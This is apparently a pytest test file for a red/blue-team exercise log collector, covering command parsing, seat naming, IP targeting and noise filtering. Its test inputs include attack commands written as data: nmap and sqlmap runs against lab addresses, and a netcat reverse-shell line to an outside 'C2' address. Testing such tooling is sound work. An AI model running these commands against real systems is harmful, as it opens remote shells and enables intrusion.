from rbcollector.seat_log_receiver import (
    SeatLogTailer,
    blue_payload_from_seat_log,
    blue_seat_destination,
    get_team_from_filename,
    ingest_seat_log_line,
    is_noise,
    parse_command_line,
    red_payload_from_seat_log,
)


class FakeStore:
    def __init__(self):
        self.appended = []
        self.known_red_seats = []

    def append(self, *, team, raw_payload, event):
        self.appended.append((team, raw_payload, event))
        return True

    def record_known_red_seat(self, *, seat):
        is_new = seat not in self.known_red_seats
        if is_new:
            self.known_red_seats.append(seat)
        return is_new


def test_get_team_from_filename_red():
    assert get_team_from_filename("red-01.cmd") == "red"


def test_get_team_from_filename_blue_a_and_b():
    assert get_team_from_filename("blue-a-01.cmd") == "blue"
    assert get_team_from_filename("blue-b-01.cmd") == "blue"


def test_get_team_from_filename_unrecognized_returns_none():
    assert get_team_from_filename("host-docker-events.cmd") is None


def test_parse_command_line_with_leading_timestamp():
    parsed = parse_command_line("2026-08-19T04:39:35+00:00 nmap -sV 10.0.0.20")
    assert parsed["timestamp"] == "2026-08-19T04:39:35+00:00"
    assert parsed["command"] == "nmap -sV 10.0.0.20"


def test_parse_command_line_without_timestamp_uses_whole_line():
    parsed = parse_command_line("cd vboo")
    assert parsed["timestamp"] is None
    assert parsed["command"] == "cd vboo"


def test_parse_command_line_blank_returns_none():
    assert parse_command_line("   ") is None


def test_red_payload_uses_source_key_for_seat_name():
    payload = red_payload_from_seat_log({"timestamp": None, "command": "nmap -sV 10.0.0.20"}, "red-01.cmd")
    assert payload["source"] == "red-01"


def test_red_payload_captures_blue_network_ip_as_target():
    """issue #62：只抓藍隊私網段（172.29./172.30.）的 IP，這是紅隊真的
    打得到的藍隊座位範圍。"""
    payload = red_payload_from_seat_log(
        {"timestamp": None, "command": "sqlmap -u http://172.30.12.10/product?id=1 --batch"}, "red-01.cmd"
    )
    assert payload["target_ip"] == "172.30.12.10"


def test_red_payload_ignores_ip_outside_blue_network():
    """跟藍隊座位無關的 IP（攻擊者自己的外洩/C2 位址）不該被當成目標，
    抓進來只會污染 destination 比對，不會提升覆蓋率。"""
    payload = red_payload_from_seat_log(
        {"timestamp": None, "command": "nc -e /bin/sh 45.33.1.20 4444"}, "red-01.cmd"
    )
    assert "target_ip" not in payload


def test_blue_seat_destination_seat_a_uses_dmz_formula():
    # ~/Metis/install.sh 的 seat_net()：blue-a 第 i 席 = 172.30.<X>.<8i+2>
    assert blue_seat_destination("blue-a-01", net_x=12) == "172.30.12.10"
    assert blue_seat_destination("blue-a-02", net_x=12) == "172.30.12.18"


def test_blue_seat_destination_seat_b_uses_internal_formula():
    # blue-b 第 i 席 = 172.29.<X>.<8i+3>
    assert blue_seat_destination("blue-b-01", net_x=12) == "172.29.12.11"
    assert blue_seat_destination("blue-b-03", net_x=12) == "172.29.12.27"


def test_blue_seat_destination_unrecognized_source_returns_none():
    assert blue_seat_destination("blue-monitor", net_x=12) is None
    assert blue_seat_destination("red-01", net_x=12) is None


def test_blue_seat_destination_out_of_range_seat_number_returns_none():
    """真的用一次性容器跑過這支函式才抓到的 bug：座位編號太大時算出來
    的最後一碼會超過合法 IPv4 octet（0-255），"blue-a-99" 算出
    "172.30.<X>.794" 這種語法上就不合法的字串——install.sh 自己有
    check_count() 的埠範圍限制擋住這種情況，這裡沒有同一層防護就得
    自己驗證算出來的值。"""
    assert blue_seat_destination("blue-a-99", net_x=12) is None
    assert blue_seat_destination("blue-b-99", net_x=12) is None


def test_blue_payload_uses_source_key_for_seat_name():
    # 之前這裡誤用 "host"，BlueAdapter 的 source 候選欄位沒有 host，會被
    # destination 候選欄位撿走，畫面上看不到席位名稱——回歸測試鎖住這個修法。
    payload = blue_payload_from_seat_log({"timestamp": None, "command": "cd vboo"}, "blue-b-01.cmd")
    assert payload["source"] == "blue-b-01"
    assert "host" not in payload


def test_blue_payload_without_net_x_has_no_destination():
    """向後相容：沒給 net_x（預設 None）就不填 destination，行為跟修
    issue #62 之前完全一樣。"""
    payload = blue_payload_from_seat_log({"timestamp": None, "command": "iptables -A INPUT -j DROP"}, "blue-a-01.cmd")
    assert "destination" not in payload


def test_blue_payload_with_net_x_fills_own_seat_destination():
    payload = blue_payload_from_seat_log(
        {"timestamp": None, "command": "iptables -A INPUT -j DROP"}, "blue-a-01.cmd", net_x=12
    )
    assert payload["destination"] == "172.30.12.10"


def test_ingest_seat_log_line_red_source_is_seat_name():
    store = FakeStore()
    ingest_seat_log_line(store, "red", "red-01.cmd", "nmap -sV 10.0.0.20")
    assert len(store.appended) == 1
    team, raw_payload, event = store.appended[0]
    assert team == "red"
    assert event["source"] == "red-01"
    assert raw_payload["filename"] == "red-01.cmd"


def test_ingest_seat_log_line_blue_source_is_seat_name_not_destination():
    store = FakeStore()
    ingest_seat_log_line(store, "blue", "blue-b-01.cmd", "cd vboo")
    assert len(store.appended) == 1
    team, _raw_payload, event = store.appended[0]
    assert team == "blue"
    assert event["source"] == "blue-b-01"
    assert event["destination"] is None


def test_ingest_seat_log_line_with_net_x_scopes_red_and_blue_to_same_seat():
    """issue #62 端到端：紅隊打對藍隊座位自己的 IP，藍隊事件帶 net_x
    算出同一個 IP，兩邊 destination 應該相等——analysis.py 既有的
    _delta_in_window() 比對邏輯就能靠這個把事後應對限制在同一席。"""
    store = FakeStore()
    ingest_seat_log_line(store, "red", "red-01.cmd", "sqlmap -u http://172.30.12.10/x --batch")
    ingest_seat_log_line(store, "blue", "blue-a-01.cmd", "iptables -A INPUT -j DROP", net_x=12)
    assert len(store.appended) == 2
    _, _, red_event = store.appended[0]
    _, _, blue_event = store.appended[1]
    assert red_event["destination"] == blue_event["destination"] == "172.30.12.10"


def test_ingest_seat_log_line_blank_line_does_not_append():
    store = FakeStore()
    ingest_seat_log_line(store, "red", "red-01.cmd", "\n")
    assert store.appended == []


def test_is_noise_pure_digits():
    assert is_noise("123456") is True
    assert is_noise("0") is True


def test_is_noise_repeated_character():
    # issue #40 重新驗證：拿真實 cmdlog.sh 新舊兩版跑過同一批鍵盤輸入後
    # 確認重複字元雜訊（如打字測試/等待時敲擊）跟退格重放修復無關，維持過濾
    assert is_noise("aaaa") is True
    assert is_noise("1111") is True   # 純數字也被過濾
    assert is_noise("----") is True
    # 兩個字元不算雜訊（可能是有效的縮寫）
    assert is_noise("aa") is False


def test_is_noise_repeated_with_spaces():
    # issue #40 重新驗證：同上，維持過濾
    assert is_noise("a a a") is True
    assert is_noise("1 1 1") is True


def test_is_noise_real_commands_pass():
    assert is_noise("nmap -sV 10.0.0.20") is False
    assert is_noise("ls -la") is False
    assert is_noise("cd /tmp") is False
    assert is_noise("sqlmap -u 'http://...'") is False


def test_ingest_seat_log_line_preserves_noise():
    # issue #20 審查意見：不在 ingest 層過濾，所有數據完整存入以供稽核。
    # 明顯雜訊的過濾工作交給顯示層（前端根據 status 決定）。
    store = FakeStore()
    ingest_seat_log_line(store, "red", "red-01.cmd", "123456")
    assert len(store.appended) == 1  # 純數字現在被保存而不是過濾掉

    store.appended = []
    ingest_seat_log_line(store, "red", "red-01.cmd", "aaaa")
    assert len(store.appended) == 1  # 重複字元也被保存


def test_ingest_seat_log_line_preserves_real_commands():
    store = FakeStore()
    ingest_seat_log_line(store, "red", "red-01.cmd", "nmap -sV 10.0.0.20")
    assert len(store.appended) == 1


def test_tailer_records_known_red_seat_even_without_new_lines(tmp_path):
    # 席位存在（檔案存在）就該被記到，不用等有新指令可以 tail——這樣
    # 「真實紅隊席位數」才不會漏掉剛開機、還沒人打字的席位。
    (tmp_path / "red-01.cmd").write_text("", encoding="utf-8")
    store = FakeStore()
    tailer = SeatLogTailer(str(tmp_path), store)
    tailer._tail_file(tmp_path / "red-01.cmd")
    assert store.known_red_seats == ["red-01"]
    assert store.appended == []  # 空檔案沒有指令可存，這是分開的兩件事


def test_tailer_does_not_record_blue_seat_as_red(tmp_path):
    (tmp_path / "blue-a-01.cmd").write_text("", encoding="utf-8")
    store = FakeStore()
    tailer = SeatLogTailer(str(tmp_path), store)
    tailer._tail_file(tmp_path / "blue-a-01.cmd")
    assert store.known_red_seats == []
